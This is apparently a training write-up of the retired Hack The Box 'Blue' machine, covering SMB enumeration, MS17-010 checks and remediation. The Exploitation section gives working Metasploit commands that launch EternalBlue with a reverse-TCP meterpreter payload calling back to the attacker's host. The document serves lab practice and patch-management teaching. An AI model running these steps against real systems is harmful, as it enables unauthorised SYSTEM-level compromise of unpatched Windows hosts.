> [!NOTE]
> **Machine notes.** Credentials, hashes and flags are redacted; output is
> illustrative. Blue is retired; complete it on Hack The Box for the real values.

## Know — Foundations and terminology

Hack The Box Blue is a retired easy Windows machine built around an unpatched SMB service. Like the TryHackMe room of the same name, it rewards checking the Windows build and SMB configuration before choosing an exploit. The path identifies a known remote code execution vulnerability and yields a SYSTEM session. The lesson is patch management and verifying prerequisites.

### Key terms

| Term | What it means in plain English |
| --- | --- |
| **Windows build** | The OS version and build number, shown by Nmap smb-os-discovery or systeminfo. |
| **EternalBlue / MS17-010** | A critical SMBv1 remote code execution vulnerability patched by Microsoft in 2017. |
| **SMBv1** | The legacy first version of SMB, disabled by default on modern Windows. |
| **Auxiliary scanner** | A Metasploit module that checks a condition without exploiting it. |
| **SYSTEM** | The highest local Windows privilege. |
| **Patch management** | The process of tracking and applying security updates. |

### Executive summary

Blue is the Hack The Box counterpart to the well-known TryHackMe room of the same
name. A Windows host exposes SMB with an unpatched service, and exploitation yields
`NT AUTHORITY\SYSTEM` directly.

The lesson is patch management: the entire compromise follows from a build number.

### Machine information

| Field | Value |
| --- | --- |
| Platform | Hack The Box |
| Machine | Blue |
| Difficulty | Easy (retired) |
| Operating system | Windows |
| Category | Windows exploitation |
| Skills | SMB enumeration, vulnerability identification, privilege context |

### Objectives

- Identify the Windows build and SMB configuration.
- Match the build to a public remote code execution issue.
- Obtain a session and confirm the privilege level.
- Explain the remediation in patch-management terms.

### Tools used

| Tool | Purpose |
| --- | --- |
| `nmap` | Service and OS detection |
| `smbclient` | Share inspection |
| Metasploit | Exploitation |
| `systeminfo` | Local patch context |

## Understand — How it works under the hood

Port 445 is open. Nmap SMB scripts reveal the OS build and whether SMBv1 is enabled. Metasploit's ms17_010 auxiliary scanner or Nmap's smb-vuln-ms17-010 script can confirm vulnerability. The exploit sends crafted SMBv1 packets that corrupt memory and execute a payload. Because the service runs as SYSTEM, the session is privileged immediately. All three conditions matter: reachable port 445, vulnerable build and SMBv1 enabled.

### How it works, step by step

1. **Scan.** Run Nmap service detection and SMB scripts on the target.
2. **Check vulnerability.** Use the MS17-010 auxiliary scanner or Nmap script and record the result.
3. **Exploit.** Use the EternalBlue module with the correct target and payload settings.
4. **Confirm.** Run sysinfo, getuid and shell commands to prove SYSTEM access.
5. **Document.** Record build, SMB evidence, exploit and missing patch.

## Practice — Step-by-step walkthrough

> Work only in an authorised lab or within a written scope. Use test accounts and test data, keep the request rate low, and stop once you have enough evidence to prove the point.

### Initial reconnaissance

```bash
nmap -Pn -sV -sC -p- <machine-ip> -oN nmap-blue.txt
```

```bash
nmap -Pn -p 445 --script smb-os-discovery,smb-security-mode,smb-protocols <machine-ip>
```

Record the OS build, SMB dialect support and signing state. The build is the
vulnerability indicator; the room name is not evidence.

### Enumeration

```bash
smbclient -L //<machine-ip>/ -N
smbmap -H <machine-ip>
```

Look for readable shares and any file that reveals patch history or credentials. On
this machine the share enumeration is secondary to the build number, but record it
anyway: in a real assessment, a readable share is its own finding.

### Vulnerability identification

Finding: an unpatched Windows build with SMBv1 enabled, reachable from the network,
is vulnerable to a known remote code execution class.

Confirm the prerequisites:

- SMBv1 negotiation succeeds.
- The build predates the vendor patch.
- Port 445 is reachable from your position.

All three must hold. A build string alone is not enough.

### Exploitation

```text
msf6 > use exploit/windows/smb/ms17_010_eternalblue
msf6 > set RHOSTS <machine-ip>
msf6 > set LHOST <your-vpn-ip>
msf6 > set PAYLOAD windows/x64/meterpreter/reverse_tcp
msf6 > run
```

If the exploit fails, check the target's boot state and your VPN routing before
changing payloads. Windows machines in labs need time to finish starting services.

### Privilege escalation

Not required. The exploit returns a SYSTEM-level session. Verify:

```text
meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM
```

```cmd
whoami /priv
systeminfo
```

The relevant observation is that the vulnerable service ran as SYSTEM, so the
service bug is a full compromise rather than a privilege boundary crossing.

### Flags and completion evidence

Flags are redacted. Record the build string, the SMB dialect result, and the `getuid`
output. Those three artefacts explain the entire path.

## Master — Advanced edge cases, chaining and defense

Masters reason about risk and alternatives. EternalBlue can crash fragile systems, so they verify the target is a lab or approved scope. They know SMB signing does not prevent EternalBlue, but disabling SMBv1 does. They check other services for credential reuse and may compare manual checks with Metasploit. They write a clear remediation: install the MS17-010 patch, disable SMBv1, block port 445 at boundaries, segment networks and monitor for exploit attempts.

### Defense and remediation

- Apply security updates promptly and retire unsupported Windows versions.
- Disable SMBv1 and restrict port 445 with firewall rules and network segmentation.
- Monitor for known exploit activity and unusual SYSTEM-level processes.

### Common beginner mistakes

- Skipping the vulnerability check and launching the exploit blind.
- Using a payload for the wrong architecture.
- Assuming a session is SYSTEM without checking.
- Reporting the CVE without evidence from the host.

### Lessons learned

- Patch level is the primary control for this class.
- SMBv1 should be disabled regardless of patch state.
- A service running as SYSTEM makes any memory-corruption bug critical.
- Framework modules hide prerequisites; read the options before running.

### Mitigation and remediation

| Issue | Control |
| --- | --- |
| Missing security update | Patch; verify with a vulnerability scanner |
| SMBv1 enabled | Disable the protocol |
| SMB exposed externally | Firewall; VPN-only management |
| No detection | Alert on exploit signatures and anomalous service creation |

### References

- Hack The Box — Blue.
- Microsoft security bulletin for the SMBv1 vulnerability class.
- MITRE ATT&CK — Exploitation of Remote Services.
